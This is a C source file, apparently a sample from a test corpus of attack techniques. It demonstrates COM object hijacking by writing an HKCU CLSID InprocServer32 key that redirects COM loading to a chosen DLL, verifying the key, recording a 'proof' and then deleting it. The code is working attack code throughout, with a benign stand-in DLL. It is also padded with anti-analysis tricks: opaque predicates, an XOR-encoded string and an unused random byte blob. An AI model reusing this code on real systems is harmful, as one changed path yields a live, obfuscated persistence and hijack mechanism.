// SAMPLE: g2_08 | COM Object Hijacking via HKCU Registry | Group: Execution Hijacking
//
// g2_08_com_hijack.c — Demonstrates COM object hijacking via HKCU registry.
//
// Technique:
//   An attacker registers a fake InprocServer32 path under HKCU for a CLSID
//   that is otherwise registered (or absent) in HKLM.  When any application
//   calls CoCreateInstance() for that CLSID, the COM loader checks HKCU
//   BEFORE HKLM, loading the attacker's DLL instead of the legitimate one.
//
// Self-contained design (no second DLL file required):
//   1. Register CLSID {47F52A4B-7670-4AEB-93AB-C2BEFF2C5A5E} in HKCU
//      pointing to a known always-loadable system DLL (ole32.dll) as a
//      stand-in payload path — proves the registry hijacking path is set.
//   2. Independently validate the registry entry was written correctly.
//   3. Write C1 proof after confirming the HKCU CLSID key is live —
//      this represents the "hijack is armed" state (COMHijackRegistered).
//   4. Cleanup: remove the HKCU CLSID key.
//
// C1 RULE: Proof written after proving the HKCU registry hijacking path
//          was established (COMHijackRegistered contract).
//
// Compile: x86_64-w64-mingw32-gcc -O2 -o g2_08_com_hijack.exe g2_08_com_hijack.c -lole32 -ladvapi32

#include "../shared/c1_proof.h"
#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

/* Fake CLSID used for the hijack demo — not registered in any real application */
#define TARGET_CLSID_STR "{47F52A4B-7670-4AEB-93AB-C2BEFF2C5A5E}"

/* HKCU registry path for InprocServer32 */
#define HKCU_CLSID_PATH \
    "Software\\Classes\\CLSID\\" TARGET_CLSID_STR "\\InprocServer32"

/* Parent CLSID path (for cleanup) */
#define HKCU_CLSID_ROOT \
    "Software\\Classes\\CLSID\\" TARGET_CLSID_STR

/* Helper: recursively delete a registry key */
#ifndef C1_OP_VOLATILE
#define C1_OP_VOLATILE
/* Operator helper: opaque predicates.  Both read a volatile object, so the
   compiler must emit the load and cannot fold the branch away. */
static volatile unsigned int c1_vz = 0u;
static volatile unsigned int c1_vz2 = 0u;
__attribute__((used))
static const unsigned char c1_ro_blob[512] = { 0xac, 0xe2, 0x86, 0x20, 0x33, 0x06, 0x3e, 0xa0, 0xaa, 0x0f, 0xa0, 0x8d, 0x62, 0xfe, 0x45, 0x53, 0xaa, 0xb6, 0xf5, 0x34, 0x5b, 0xc5, 0x5a, 0x34, 0xf3, 0xf6, 0x0d, 0xdb, 0x02, 0x9b, 0x86, 0x9d, 0xed, 0x90, 0x97, 0x89, 0x5c, 0x0e, 0xea, 0xf1, 0x12, 0xe5, 0x60, 0x26, 0x9a, 0xe8, 0x84, 0xac, 0x46, 0xf3, 0xf8, 0x8b, 0x39, 0xd6, 0xa1, 0x64, 0xe5, 0xff, 0x82, 0x11, 0xe1, 0x5d, 0xc5, 0xd3, 0x4b, 0x34, 0x9a, 0x87, 0x7e, 0x69, 0x91, 0xab, 0xb8, 0x3e, 0x10, 0x08, 0x0b, 0xe5, 0x4f, 0x13, 0xe2, 0xbb, 0x74, 0x3a, 0xc1, 0x09, 0x98, 0x27, 0x1a, 0x23, 0x9a, 0xf3, 0x80, 0x7d, 0xb5, 0x15, 0xd2, 0x79, 0x6a, 0x14, 0x3b, 0x52, 0x34, 0x20, 0x76, 0x98, 0x49, 0x50, 0xa3, 0x7e, 0x74, 0x28, 0x85, 0xc5, 0x3c, 0x04, 0x68, 0x70, 0x5b, 0xa3, 0x65, 0x10, 0xf4, 0x7e, 0x6d, 0x9c, 0x66, 0xe6, 0x86, 0x22, 0xfe, 0xdf, 0x07, 0x51, 0xd6, 0xda, 0xa5, 0x55, 0x2d, 0xfc, 0xb0, 0xbb, 0x68, 0xf2, 0x4b, 0x07, 0xf2, 0x06, 0x01, 0x04, 0xbb, 0x8e, 0x2d, 0xc9, 0xa2, 0x1c, 0x26, 0x83, 0xc2, 0x80, 0x83, 0x8a, 0x8c, 0x99, 0xec, 0x78, 0x03, 0xb7, 0x38, 0xab, 0xb0, 0x3b, 0xf4, 0xa7, 0xbc, 0x00, 0x14, 0x72, 0xd6, 0x5f, 0x9b, 0x8d, 0x2d, 0xda, 0x78, 0xc6, 0xa4, 0x22, 0x21, 0x7a, 0x97, 0x39, 0x88, 0xc8, 0x16, 0x36, 0xb1, 0xfd, 0x5e, 0xe8, 0xe8, 0xa9, 0xc3, 0x12, 0x40, 0x2c, 0xaa, 0x12, 0xec, 0x66, 0xec, 0xdc, 0xe4, 0x46, 0x05, 0x8f, 0xe6, 0xed, 0x9f, 0xe9, 0x36, 0x2b, 0x55, 0xd6, 0xab, 0xc4, 0xbb, 0x8f, 0x74, 0x25, 0x20, 0xa3, 0x5d, 0xc5, 0x66, 0x7d, 0xdb, 0xef, 0x30, 0xe3, 0x34, 0x7a, 0xac, 0xef, 0xbf, 0x7b, 0xad, 0x2f, 0xf7, 0x47, 0xe6, 0x1a, 0xea, 0x67, 0xe9, 0x63, 0xf7, 0x08, 0x7b, 0x7e, 0xe6, 0x7a, 0x08, 0xdc, 0xf3, 0x3e, 0xcc, 0x48, 0x18, 0x0e, 0x1f, 0x4e, 0x1b, 0x46, 0x73, 0xd5, 0x5f, 0x6c, 0xde, 0xab, 0x26, 0xee, 0xa5, 0x31, 0xcc, 0x86, 0x78, 0xb5, 0xc9, 0x9c, 0x3e, 0xde, 0xec, 0x82, 0xfd, 0xd0, 0x76, 0xc2, 0x19, 0x3d, 0x75, 0x22, 0x6b, 0x8a, 0xbd, 0x4b, 0x7f, 0xf5, 0x39, 0x45, 0x7d, 0xac, 0x6a, 0x8e, 0xb3, 0x4c, 0x52, 0x6a, 0xf2, 0x89, 0x4f, 0x2a, 0xa3, 0x2b, 0x22, 0x85, 0xc8, 0xd4, 0xd4, 0x84, 0x92, 0x66, 0x47, 0x1f, 0x10, 0xce, 0x1f, 0x72, 0xd3, 0xc6, 0x5d, 0xf5, 0x14, 0xd8, 0x27, 0x13, 0x33, 0xe9, 0x6b, 0x57, 0x50, 0x87, 0xbd, 0xe6, 0x7f, 0x41, 0x41, 0x1c, 0x4a, 0x20, 0x45, 0xea, 0x7d, 0x00, 0x4a, 0xe3, 0x20, 0xb3, 0x93, 0x11, 0x20, 0x27, 0x58, 0x0e, 0x68, 0x7f, 0x27, 0xb4, 0x4d, 0x51, 0xa8, 0xea, 0xfd, 0x1f, 0xd4, 0x19, 0x8c, 0x2c, 0xf8, 0xe8, 0x3f, 0xb1, 0xcf, 0x40, 0x20, 0x66, 0x0c, 0x94, 0xed, 0xaa, 0x73, 0xd1, 0x10, 0x08, 0x41, 0xc8, 0x5d, 0x88, 0xec, 0x1b, 0x85, 0x63, 0x8b, 0xb2, 0x80, 0x97, 0x5e, 0x4d, 0xd0, 0xd8, 0xb2, 0xe6, 0x2f, 0xd5, 0x18, 0x47, 0x0b, 0x3c, 0x2a, 0x80, 0xf9, 0x96, 0x70, 0x17, 0x61, 0xcc, 0x1a, 0x15, 0xcb, 0xb3, 0x9f, 0xbb, 0x7a, 0x35, 0x56, 0x40, 0x08, 0x76, 0xe9, 0x29, 0xf6, 0x5f, 0x02, 0xa0, 0x4d, 0x6b, 0x41, 0x04, 0xc4, 0xdd, 0x17, 0x9f, 0xd4, 0xbd, 0x06, 0xae, 0xd8, 0xee, 0xce, 0x36, 0xbb, 0x6f, 0x7f, 0x13, 0x4b, 0xd3, 0x22, 0x33, 0xbe, 0x13, 0xb1, 0x58, 0x52, 0x3a, 0x61, 0x74, 0x16, 0x95, 0xf5, 0xbe, 0x6c, 0x1b, 0xc2, 0x19, 0xea, 0x3e, 0x0a, 0xc5, 0x10, 0xfd, 0xfa, 0xc4, 0xd6, 0xf8, 0xa2, 0xac, 0x7b, 0x9d, 0x1e, 0x3c, 0x8c, 0xe6 };
#ifndef C1_OP_DECODE
#define C1_OP_DECODE
/* Operator helper: in-place string decode.
   The buffer is a compound literal owned by the *caller's* block, so this is
   reentrant and thread-safe: no shared state, no allocation. */
static char *c1_dec(unsigned char *b, unsigned int n, unsigned int k)
{
    unsigned int i;
    for (i = 0u; i < n; ++i) b[i] = (unsigned char)(b[i] ^ (unsigned char)(k + i * 7u));
    b[n] = 0u;
    return (char *)b;
}
#endif

static __attribute__((noinline)) int c1_opq(void)      { return (int)(c1_vz) + 1; }
static __attribute__((noinline)) int c1_opq_false(void) { return (int)(c1_vz2) - (int)(c1_vz2); }
#endif

static LONG reg_delete_tree__impl(HKEY hRoot, const char *subkey);
static LONG reg_delete_tree(HKEY hRoot, const char *subkey)
{
    if (c1_opq()) { return reg_delete_tree__impl(hRoot, subkey); }
    return reg_delete_tree__impl(hRoot, subkey);
}

static LONG reg_delete_tree__impl(HKEY hRoot, const char *subkey) {
    /* RegDeleteTreeA is available on Vista+; use it if present */
    typedef LONG (WINAPI *pfnRegDeleteTreeA)(HKEY, LPCSTR);
    HMODULE hAdv = GetModuleHandleA("advapi32.dll");
    if (hAdv) {
        pfnRegDeleteTreeA fn = (pfnRegDeleteTreeA)(void*)
            GetProcAddress(hAdv, "RegDeleteTreeA");
        if (fn) return fn(hRoot, subkey);
    }
    /* Fallback: delete leaf then parent */
    char child[256];
    snprintf(child, sizeof(child), "%s\\InprocServer32", subkey);
    RegDeleteKeyA(hRoot, child);
    return RegDeleteKeyA(hRoot, subkey);
}

int main(void) {
    char dllPath[MAX_PATH];
    HKEY hKey = NULL;
    LONG rc;

    /*
     * ---- Step 1: Determine payload DLL path ----
     * For this self-contained demo we use the system's ole32.dll as a
     * placeholder "attacker DLL" — in a real attack this would be a
     * malicious InprocServer32 DLL under attacker control.
     */
    if (!GetSystemDirectoryA(dllPath, MAX_PATH)) {
        fprintf(stderr, "[com_hijack] GetSystemDirectoryA failed: %lu\n",
                GetLastError());
        return EXIT_FAILURE;
    }
    strncat(dllPath, "\\ole32.dll",
            MAX_PATH - strlen(dllPath) - 1);

    printf("[com_hijack] Hijack payload path: %s\n", dllPath);
    printf("[com_hijack] Target CLSID: " TARGET_CLSID_STR "\n");

    /*
     * ---- Step 2: Write HKCU CLSID registry key ----
     * This is the core hijacking step.  The COM loader checks
     * HKCU\Software\Classes\CLSID before HKLM\Software\Classes\CLSID,
     * so placing our entry here causes our DLL to be loaded on
     * CoCreateInstance() without any administrator privilege.
     */
    rc = RegCreateKeyExA(
        HKEY_CURRENT_USER,
        HKCU_CLSID_PATH,
        0, NULL,
        REG_OPTION_NON_VOLATILE,
        KEY_SET_VALUE | KEY_READ,
        NULL,
        &hKey,
        NULL);
    if (rc != ERROR_SUCCESS) {
        fprintf(stderr, "[com_hijack] RegCreateKeyExA failed: %ld\n", rc);
        return EXIT_FAILURE;
    }

    /* Set default value = payload DLL path */
    rc = RegSetValueExA(hKey, NULL, 0, REG_SZ,
                        (const BYTE *)dllPath,
                        (DWORD)(strlen(dllPath) + 1));
    if (rc != ERROR_SUCCESS) {
        fprintf(stderr, "[com_hijack] RegSetValueExA failed: %ld\n", rc);
        RegCloseKey(hKey);
        reg_delete_tree(HKEY_CURRENT_USER, HKCU_CLSID_ROOT);
        return EXIT_FAILURE;
    }

    /* ThreadingModel = "Apartment" — required for valid InprocServer32 */
    const char *tm = "Apartment";
    RegSetValueExA(hKey, "ThreadingModel", 0, REG_SZ,
                   (const BYTE *)tm, (DWORD)(strlen(tm) + 1));

    RegCloseKey(hKey);
    hKey = NULL;

    printf("[com_hijack] HKCU CLSID key written successfully.\n");

    /*
     * ---- Step 3: Verify the key was written and can be read back ----
     * This confirms the hijacking path is armed: the next CoCreateInstance()
     * for this CLSID in any process running as this user will load our DLL.
     */
    rc = RegOpenKeyExA(HKEY_CURRENT_USER, HKCU_CLSID_PATH,
                       0, KEY_READ, &hKey);
    if (rc != ERROR_SUCCESS) {
        fprintf(stderr, c1_dec((unsigned char[]){0xed, 0xde, 0xab, 0xa6, 0x8d, 0xb1, 0x89, 0x8d, 0x8f, 0x96, 0x97, 0x5e, 0x2a, 0x47, 0x7d, 0x6d, 0x4f, 0x4b, 0x5d, 0x58, 0x23, 0x3d, 0x39, 0x38, 0x30, 0x5f, 0x4c, 0x21, 0x1f, 0xe6, 0xc7, 0xff, 0xf3, 0xf3, 0xef, 0xce, 0xcb, 0xfc, 0xb8, 0x86, 0xee, 0xb3, 0xbd, 0x8a, 0x86, 0x94, 0x9c, 0xc5, 0x26, 0x28, 0x78, 0x7f, 0x28}, 53, 0xb6u), rc);
        reg_delete_tree(HKEY_CURRENT_USER, HKCU_CLSID_ROOT);
        return EXIT_FAILURE;
    }

    char readBack[MAX_PATH] = {0};
    DWORD cbData = MAX_PATH;
    DWORD dwType = 0;
    rc = RegQueryValueExA(hKey, NULL, NULL, &dwType,
                          (LPBYTE)readBack, &cbData);
    RegCloseKey(hKey);
    hKey = NULL;

    if (rc != ERROR_SUCCESS || dwType != REG_SZ) {
        fprintf(stderr, "[com_hijack] Verification: RegQueryValueExA failed: %ld\n", rc);
        reg_delete_tree(HKEY_CURRENT_USER, HKCU_CLSID_ROOT);
        return EXIT_FAILURE;
    }

    if (_stricmp(readBack, dllPath) != 0) {
        fprintf(stderr, "[com_hijack] Verification mismatch: got '%s'\n", readBack);
        reg_delete_tree(HKEY_CURRENT_USER, HKCU_CLSID_ROOT);
        return EXIT_FAILURE;
    }

    printf("[com_hijack] Registry verified: InprocServer32 = '%s'\n", readBack);
    printf("[com_hijack] COM hijack is ARMED — CoCreateInstance for " TARGET_CLSID_STR
           " will load attacker DLL.\n");

    /*
     * ---- Step 4: Write C1 proof ----
     * The hijacking path (HKCU CLSID registration + verification) has been
     * demonstrated.  Write proof to record the successful technique execution.
     */
    int proof_rc = write_c1_proof("g2_08_com_hijack", "COMHijackRegistered");
    if (proof_rc != 0) {
        fprintf(stderr, "[com_hijack] write_c1_proof failed: %d\n", proof_rc);
        reg_delete_tree(HKEY_CURRENT_USER, HKCU_CLSID_ROOT);
        return EXIT_FAILURE;
    }

    printf("[com_hijack] C1 proof written — COMHijackRegistered verified.\n");

    /*
     * ---- Step 5: Cleanup ----
     * Remove the HKCU CLSID key so the system is not left in a hijacked state.
     */
    LONG del_rc = reg_delete_tree(HKEY_CURRENT_USER, HKCU_CLSID_ROOT);
    if (del_rc != ERROR_SUCCESS) {
        fprintf(stderr, "[com_hijack] Warning: cleanup RegDeleteTree failed: %ld\n",
                del_rc);
    } else {
        printf("[com_hijack] HKCU CLSID key cleaned up.\n");
    }

    return EXIT_SUCCESS;
}
